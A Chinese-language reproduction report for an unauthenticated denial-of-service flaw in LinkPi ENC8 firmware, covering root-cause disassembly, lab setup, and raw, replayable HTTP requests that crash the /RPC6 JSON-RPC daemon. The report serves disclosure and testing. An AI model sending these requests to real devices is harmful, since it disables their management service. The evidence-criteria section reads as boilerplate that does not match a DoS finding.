# VULN-jsonrpc-null-deref-dos —— LinkPi ENC8 20260930 JSON-RPC daemon 空指针解引用（`/RPC6` 未认证请求未知对象 → daemon SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC8（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`）
- 组件：`/link/bin/Monitor`（aarch64 Qt/自研 `JsonRPCServer`，nginx `/RPC6` 反代 127.0.0.1:7020）
- 根因：
  - `Monitor` 的 `JsonRPCServer::call`（`/usr/lib/libLinkBase.so.1.0.0`，aarch64，符号 `_ZN13JsonRPCServer4callE7QString5QListI8QVariantE` @ 0x33e60，2544 字节）把 method 拆成 `object.function`，在 object 表里查 object 名（`QMapData<QString,QObject*>::findNode`，0x34044）；
  - 查不到时走 0x34688 的 createNode 分支，为未知 object 名新建节点且 QObject* value 保持 NULL（0x34748 `str xzr, [x0, #0x20]`），随后 `b 0x34058` 回到 0x3405c `ldr x1, [x0]`（x0=NULL）取 vtable → SIGSEGV；
  - nginx `/RPC6`（`proxy_pass http://127.0.0.1:7020/RPC;`）暴露在 80 端口且不做鉴权。
- 触发：未认证 `POST /RPC6`，JSON-RPC method 为未知对象（如 `rpcz_055f25ff.no_such_method`）→ daemon 崩溃；之后请求返回 502。
- 可观察现象（实测）：
  - 基线：`remote.getState`（已知 object、未知 function）→ 200 `{"result":null}`（daemon 存活）。
  - 触发后：同一 method 再请求返回 502，且基线 `remote.getState` 也 502（daemon 已崩）。
- 证据：`evidence/VULN-jsonrpc-null-deref-dos.pcap`（66 帧，sha256 `7f80fa327e73caa9c0c8da518f26b128cc5509d105f9554bcf67bcf5ab98e483`）、`poc/VULN-jsonrpc-null-deref-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真机由 init.sh/app.sh 拉起；出厂默认运行 Monitor）。
- 本实验容器内：镜像只起 php-fpm 与 nginx，用 docker exec 手工按固件方式启动 Monitor：`QT_QPA_PLATFORM=minimal QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms /link/bin/Monitor`（ENC8 是 aarch64，直接原生运行，不经 qemu）。
- ENC8 Monitor 注册了 `remote` 对象：`remote.getState`（已知 object、未知 function）返回 200 `{"result":null}`，即基线请求可用；未登记的 object 前缀进入上述 NULL 解引用。同一 `JsonRPCServer::call` 缺陷在 `/RPC2` NetManager 上也可达（见 `VULN-jsonrpc-null-deref-netmanager-dos`）。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；Monitor 在真机是否被守护循环拉起（会恢复）未实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc8-20260930.zip`（192,649,996 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc8-20260930.zip`）
  - zip sha256：`9dcaa18776e9d6cab4d77a2f763469c03c10de737b1f1d67b903477c53aad37a`
  - `rootfs.ext4`（Android sparse ext4，392,832,984 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`70a15c70036fb29b8e7e3ab6ae079de30ee54d2caf8982515e1d8dd58ca0462e`
  - sparse→raw（`sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`7f9021d29f1eaf40a0c2c07ac4964e7db77c0679ba2a8dad384101ee2c9f2a48`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC4 SS528 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware}.json`、`link/config/default/{board,config,group,hardware}.json`、
    `link/config/edid/edid.bin`、`link/config/fac`、`link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`（全部 PHP）、`/link/shell`、`/link/bin`、`/link/script`、`/usr/nginx`、`/usr/php` **逐字节一致**
    → 既有的 20 条迁移 VULN 根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-enc8:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；vendor 二进制为 aarch64（glibc 2.29）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（容器内 `127.0.0.1:8888/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头 `X-Powered-By`）、
    php-fpm 以 root（`-R`）。
  - vendor nginx/php-fpm 是 UPX 3.94 打包的 aarch64 二进制，在本 arm64 VM 上原生执行 SIGILL
    （与 ENC4 HI3531DV200 交付同一现象），因此容器入口用 `qemu-aarch64-static` 运行，参数与
    `/link/shell/init/service.sh` 一致：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - vendor `/usr/nginx/sbin/nginx` 原样改名为 `nginx.vendor`，原路径放 qemu shim
    （`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`），使 PHP 的
    `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')`（`link/webflex/link/ctx/root.php:223`）
    仍运行同一 vendor 二进制。
  - 入口以带 `nginx: master process` 串的 qemu 路径名（symlink）启动 master：qemu-user 下
    /proc/<pid>/cmdline 是 qemu 自己的 argv，vendor nginx 的 setproctitle 只在 guest 内存里，
    `ps -ef` 看不到；vendor `/link/script/shell/mk_nginx_dev.sh` 的 `procExists nginx`
    以 `ps -ef | grep 'nginx: master process'` 判定 reload 还是启动，真机 nginx 原生运行时该串可见。
    该适配不改厂商文件、不改脚本，只补回 qemu-user 丢失的进程标题。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，关键字 LinkPi）。
- **与 ENC4 SS528 20260930 的差异**：
  1. 同芯片（SigmaStar SS528V100，aarch64 / glibc 2.29），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`hardware.json` 的 `model`/`fac` 为 `ENC8`、`interfaceV` 为 HDMI-1..HDMI-8（8 路 HDMI）、
     `capability.maxInput=4K30` / `maxOutput=4K60` / `extraVo=VGA` / `decode.channels=8`、
     `gpio.name=gpio25_1` / `gpio.mux=bspmm 0x010FF0048 0x0` / `gpio.index=201`（`gpio.type` 仍 `sysfs`）；
     `board.json` 为 HDMI-1..HDMI-8 输入 + HDMI-OUT/Line-In/Line-Out 音频口；`link/config/edid/edid.bin` 不同；
     `config.json` 73,473 字节；`group.json` 的 `type` 为 `ENC8`；无 `/link/config/led` 目录；
  3. BusyBox 为 **v1.31.1**（2023-01-30）—— 其 `tar` 拒绝创建穿越的 symlink 成员；
  4. `/link/bin/Monitor` 存在（`/RPC6` 反代 127.0.0.1:7020）；`libLinkBase.so.1.0.0` 的
     `JsonRPCServer::call` @0x33e60（aarch64，2544 字节）空指针路径仍在（见 `VULN-jsonrpc-null-deref-dos`）；
  5. daemon 集合与 ENC4 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 Monitor（`QT_QPA_PLATFORM=minimal`；ENC8 为 aarch64，直接原生运行，不经 qemu）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc8_20260930 linkpi-enc8:20260930
PORT=$(docker port linkpi_enc8_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc8_20260930 /hostbin/busybox sh -c '. /etc/profile; export QT_QPA_PLATFORM=minimal QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms; /link/bin/Monitor > /tmp/monitor.log 2>&1'
# 等 /RPC6 remote.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC6` | 200 | 58 |
| 19 | `GET /dashboard.php` | 302 |  |
| 32 | `POST /RPC6` | 502 | 157 |
| 46 | `POST /RPC6` | 502 | 157 |
| 59 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：`POST /RPC6` 已注册对象 + 未知函数 → HTTP 200 `{"result": null}`（daemon 存活，分发正常）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 70
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5e3c7a81c4c5f1fc95517782
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "remote.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 2 步：对照：`GET /dashboard.php` → 302（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5e3c7a81c4c5f1fc95517782
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=b71ffa258235decaae8c33b427f32dae; path=/
Location: /login.php
```

### 第 3 步：触发：`POST /RPC6` 方法名的对象前缀是未注册对象 → `{<random>.no_such_method}` → 502（`/link/bin/Monitor` 段错误崩溃）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5e3c7a81c4c5f1fc95517782
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_b9b06eba.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 4 步：验证：再发基线的已知方法 → 仍 502（daemon 没有自行恢复）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 70
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5e3c7a81c4c5f1fc95517782
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "remote.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5e3c7a81c4c5f1fc95517782
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=7e389b1279bb4212714abefbb33c13d0; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-dos.pcap`：**66 帧**；sha256 `7f80fa327e73caa9c0c8da518f26b128cc5509d105f9554bcf67bcf5ab98e483`
- nonce：`RV-5e3c7a81c4c5f1fc95517782`（MANIFEST 同名；PCAP 原始字节出现 **5** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57813`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC6 remote.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC6 method rpcz_b9b06eba.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat remote.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端崩溃面。
- 真机守护循环下 Monitor 的恢复时间。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
